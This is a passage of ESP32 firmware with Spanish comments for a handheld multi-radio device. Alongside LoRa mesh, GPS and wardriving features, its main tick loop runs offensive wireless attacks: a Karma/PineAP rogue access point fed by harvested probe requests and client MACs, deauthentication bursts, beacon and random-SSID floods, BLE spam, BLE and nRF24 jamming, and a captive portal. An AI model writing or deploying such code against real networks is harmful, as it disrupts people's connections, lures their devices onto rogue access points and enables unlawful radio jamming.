    uint32_t deadline = millis() + 2000; bool got = false;
    while (millis() < deadline) {
      if (loraRxFlag) {
        loraRxFlag = false;
        size_t len = radio.getPacketLength(); uint8_t b[64]; if (len > 63) len = 63;
        if (radio.readData(b, len) == RADIOLIB_ERR_NONE) { b[len] = 0;
          if (strstr((char*)b, "PONG")) { got = true; break; } }
        radio.startReceive();
      }
      delay(5);
    }
    if (got) emitf("OK|lora.ping rtt=%lums rssi=%.1f", (unsigned long)(millis() - t0), radio.getRSSI());
    else emit("ERR|lora.ping: sin respuesta (necesita 2do nodo con auto-pong)");
    if (wasSniff) radio.startReceive(); else radio.standby();
  } else if (cmd == "mesh.start") {
    if (!loraOk) { emit("ERR|lora: no init"); return; }
    if (arg.length()) { float f = arg.toFloat(); if (f >= 150 && f <= 960) { loraFreqMHz = f; radio.setFrequency(f); } }
    { uint8_t z[16] = {0}, k[16] = {0}, rk[176]; aesExpandKey(k, rk); aesEncBlock(rk, z);
      bool aesOk = (z[0] == 0x66 && z[1] == 0xe9 && z[15] == 0x2e);
      emitf("OK|mesh.aes.selftest=%s", aesOk ? "ok" : "FALLA"); }
    meshRadioConfig();
    radio.setDio1Action(onLoraDio); radio.startReceive();
    meshActive = true; loraSniff = false; g_mode = "mesh";
    emitf("OK|mesh.start freq=%.3f (LongFast SF11/BW250/CR5, clave por defecto)", loraFreqMHz);
  } else if (cmd == "mesh.stop") {
    meshActive = false; radio.standby(); g_mode = "idle";
    loraInit(); radio.setFrequency(loraFreqMHz);   // restaurar config LoRa normal
    emit("OK|mesh.stop");
  } else if (cmd == "mesh.toggle") {
    if (meshActive) { cmd_dispatch("mesh.stop"); } else { cmd_dispatch("mesh.start"); }
    return;

  // ---- IR / NFC / sub-GHz: desactivados hasta montar el circuito (ver HARDWARE.md) ----
  } else if (cmd == "ir.rx" || cmd == "ir.send") {
#if FEATURE_IR
    emit("OK|ir: TODO (hardware presente)");   // implementar con RMT cuando el circuito esté
#else
    emit("ERR|ir: deshabilitado (falta receptor/emisor IR; ver HARDWARE.md). Pines previstos RX=15 TX=16");
#endif
  } else if (cmd == "nfc.scan" || cmd == "nfc.read") {
#if FEATURE_NFC
    emit("OK|nfc: TODO (hardware presente)");
#else
    emit("ERR|nfc: deshabilitado (falta PN532; ver HARDWARE.md). Bus SPI del LoRa + CS=7");
#endif
  } else if (cmd == "subghz.rx" || cmd == "subghz.scan" || cmd == "subghz.tx") {
#if FEATURE_SUBGHZ
    emit("OK|subghz: TODO (hardware presente)");
#else
    emit("ERR|subghz: deshabilitado (falta CC1101 433MHz; ver HARDWARE.md). Bus SPI del LoRa + CS=4 GDO0=5 GDO2=6");
#endif

  } else if (cmd == "gps.status") {
    emitf("OK|gps fix=%d sats=%d lat=%s lon=%s utc=%s",
          g_gpsFix, g_gpsSats, g_latStr.c_str(), g_lonStr.c_str(), g_utcStr.c_str());
  } else if (cmd == "gps.nmea.start") { nmeaStream = true; emit("OK|nmea.start");
  } else if (cmd == "gps.nmea.stop")  { nmeaStream = false; emit("OK|nmea.stop");
  } else if (cmd == "gps.nmea.toggle") { nmeaStream = !nmeaStream; emit(nmeaStream ? "OK|nmea.start" : "OK|nmea.stop");

  } else if (cmd == "war.start" || cmd == "war.toggle") {
    if (cmd.endsWith("toggle") && wardriveActive) { wardriveActive = false; g_mode = "idle"; emit("OK|war.stop"); return; }
    wardriveActive = true; wardriveLast = 0; g_mode = "wardrive"; emit("OK|war.start");
  } else if (cmd == "war.stop") {
    wardriveActive = false; g_mode = "idle"; emit("OK|war.stop");

  } else {
    emitf("ERR|cmd desconocido: %s", cmd.c_str());
  }
}

// ===================== Init / Tick =====================
void modules_init() {
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  WiFi.setSleep(true);   // modem-sleep: habilita arbitraje de coexistencia WiFi/BLE
  // NOTA: promiscuo se activa SOLO durante deauth/beacon; si no, rompe wifi.scan.
  GPS.begin(GNSS_BAUD, SERIAL_8N1, PIN_GNSS_TX, PIN_GNSS_RX);
  loraInit();
  rf24Init();   // autodetecta el nRF24 en el bus SPI del LoRa (ya inicializado)
}

void modules_tick() {
  gps_feed();
  pollWifiScan();
  if (portalActive) { if (portalDns) portalDns->processNextRequest(); if (portalSrv) portalSrv->handleClient(); }
  if (pcapActive) pcapTick();
  if (bleSpam && millis() - bleSpamLast > 30) { bleSpamLast = millis(); bleSpamTick(); }
  if (bleJam && millis() - bleJamLast > 20) { bleJamLast = millis(); bleJamTick(); }
  if (rf24Jam) rf24JamTick();
  if (wifiSniff) {
    // emitir probe requests cosechados
    while (probeTail != probeHead) {
      ProbeEvt e = *(ProbeEvt*)&probeRing[probeTail];
      probeTail = (probeTail + 1) % PROBE_RING;
      if (e.ssid[0]) emitf("PROBE|%02X:%02X:%02X:%02X:%02X:%02X|%s|%d",
        e.mac[0],e.mac[1],e.mac[2],e.mac[3],e.mac[4],e.mac[5], e.ssid, e.rssi);
      if (karmaActive && e.ssid[0]) {           // cosechar SSID + MAC del cliente (PineAP)
        String s = e.ssid; bool dup = false;
        for (auto& k : karmaList) if (k.ssid == s) { dup = true; break; }
        if (!dup && karmaList.size() < 24) {
          KarmaEnt ke; ke.ssid = s;
          snprintf(ke.mac, sizeof ke.mac, "%02X:%02X:%02X:%02X:%02X:%02X",
                   e.mac[0],e.mac[1],e.mac[2],e.mac[3],e.mac[4],e.mac[5]);
          karmaList.push_back(ke);
          emitf("KARMA+|%s|%s", ke.mac, s.c_str());
        }
      }
    }
    // emitir SSID revelados de APs ocultos (dedup por bssid+ssid)
    static std::vector<String> revSeen;
    while (revTail != revHead) {
      RevealEvt e = *(RevealEvt*)&revRing[revTail];
      revTail = (revTail + 1) % REVEAL_RING;
      if (!e.ssid[0]) continue;
      char bs[18];
      snprintf(bs, sizeof bs, "%02X:%02X:%02X:%02X:%02X:%02X",
               e.bssid[0],e.bssid[1],e.bssid[2],e.bssid[3],e.bssid[4],e.bssid[5]);
      String key = String(bs) + "|" + e.ssid;
      bool dup = false; for (auto& r : revSeen) if (r == key) { dup = true; break; }
      if (dup) continue;
      if (revSeen.size() < 40) revSeen.push_back(key);
      emitf("REVEAL|%s|%s|%d", bs, e.ssid, e.rssi);
      // si el AP está en el store del picker como <oculto>, completar su SSID
      for (int i = 0; i < g_uiApCount; i++)
        if (!strcasecmp(g_uiAp[i].bssid, bs) && g_uiAp[i].ssid[0] == '<')
          snprintf(g_uiAp[i].ssid, sizeof g_uiAp[i].ssid, "%s", e.ssid);
    }
    // emitir estaciones (cliente ↔ AP)
    while (staTail != staHead) {
      StaEvt s = *(StaEvt*)&staRing[staTail];
      staTail = (staTail + 1) % STA_RING;
      emitf("STA|%02X:%02X:%02X:%02X:%02X:%02X|%02X:%02X:%02X:%02X:%02X:%02X|%d",
        s.cli[0],s.cli[1],s.cli[2],s.cli[3],s.cli[4],s.cli[5],
        s.bssid[0],s.bssid[1],s.bssid[2],s.bssid[3],s.bssid[4],s.bssid[5], s.rssi);
    }
    // channel hop 1/6/11 si está en modo hop
    if (sniffCh == 0 && millis() - sniffHopLast > 300) {
      sniffHopLast = millis();
      const int hops[] = {1, 6, 11};
      sniffHopIdx = (sniffHopIdx + 1) % 3;
      esp_wifi_set_channel(hops[sniffHopIdx], WIFI_SECOND_CHAN_NONE);
    }
    // resumen cada 1s
    if (millis() - sniffLast > 1000) {
      sniffLast = millis();
      emitf("SNIFF|mgmt=%lu data=%lu ctrl=%lu beacon=%lu probe=%lu eapol=%lu sta=%lu",
        (unsigned long)snMgmt,(unsigned long)snData,(unsigned long)snCtrl,
        (unsigned long)snBeacon,(unsigned long)snProbe,(unsigned long)snEapol,(unsigned long)snSta);
    }
  }
  if (karmaActive) { static uint32_t t = 0; if (millis() - t > 100) { t = millis();
      for (auto& k : karmaList) sendBeacon(k.ssid, 1 + (int)(millis() / 1000) % 11); } }
  if (deauthActive) { static uint32_t t = 0; if (millis() - t > 100) { t = millis(); sendDeauthBurst(); } }
  if (beaconActive) { static uint32_t t = 0; if (millis() - t > 100) { t = millis();
      for (auto& s : beaconSsids) sendBeacon(s, 1 + (int)(millis() / 1000) % 11); } }
  if (floodActive) { static uint32_t t = 0; if (millis() - t > 50) { t = millis();
      for (int i = 0; i < 12; i++) { char s[12]; int n = 6 + random(6);
        for (int j = 0; j < n; j++) s[j] = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"[random(32)];
        s[n] = 0; sendBeacon(String(s), 1 + random(11)); } } }
  if ((loraSniff || meshActive) && loraRxFlag) {
    loraRxFlag = false;
    size_t len = radio.getPacketLength();
    uint8_t buf[256]; if (len > sizeof buf) len = sizeof buf;
    int st = radio.readData(buf, len);
    if (st == RADIOLIB_ERR_NONE) {
      float rssi = radio.getRSSI(), snr = radio.getSNR();
      if (meshActive) {
        meshDecodeAndEmit(buf, (int)len, rssi, snr);
      } else {
        String hex; for (size_t i = 0; i < len; i++) { char h[3]; snprintf(h, 3, "%02X", buf[i]); hex += h; }
        emitf("LORAPKT|%d|%.1f|%.1f|%s", (int)len, rssi, snr, hex.c_str());
        if (len >= 4 && len < 64) { buf[len] = 0;    // auto-pong: responder PING con PONG
          if (strstr((char*)buf, "PING")) { radio.transmit("PONG"); }
        }
      }
    }
    radio.startReceive();
  }
  if (wardriveActive && !wifiScanning && millis() - wardriveLast > 5000) {
    wardriveLast = millis();
    startWifiScan(1);
  }
}
